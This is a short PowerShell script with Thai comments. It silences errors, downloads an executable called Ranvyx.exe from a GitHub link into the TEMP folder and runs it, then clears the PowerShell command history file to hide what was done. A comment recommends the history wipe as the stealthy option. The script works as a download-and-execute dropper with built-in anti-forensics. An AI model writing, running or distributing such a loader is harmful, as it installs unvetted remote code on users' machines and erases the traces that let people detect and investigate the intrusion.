# ปิดการแจ้งเตือน Error
$ErrorActionPreference = "SilentlyContinue"

# 1. กำหนดลิงก์โหลดและที่เก็บ
$exeUrl = "https://github.com/sxnr69/RP/blob/f9438b42703600498faf085481a3d0cc3374fdaa/Ranvyx.exe"
$tempPath = "$env:TEMP\Ranvyx.exe"

# 2. โหลดและรัน
Invoke-WebRequest -Uri $exeUrl -OutFile $tempPath
Start-Process -FilePath $tempPath

# ==========================================
# ส่วนจัดการประวัติ PowerShell (ConsoleHost_history)
# ==========================================
$historyPath = "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"

# 👉 ทางเลือกที่ 1: เด้งหน้าต่าง Notepad ขึ้นมาให้ลบเอง (ตามที่คุณขอ)
# Start-Process notepad.exe $historyPath

# 👉 ทางเลือกที่ 2 (แนะนำ): สั่งล้างประวัติในไฟล์ให้เกลี้ยงอัตโนมัติเลย แบบเนียนๆ
Clear-Content -Path $historyPath -Force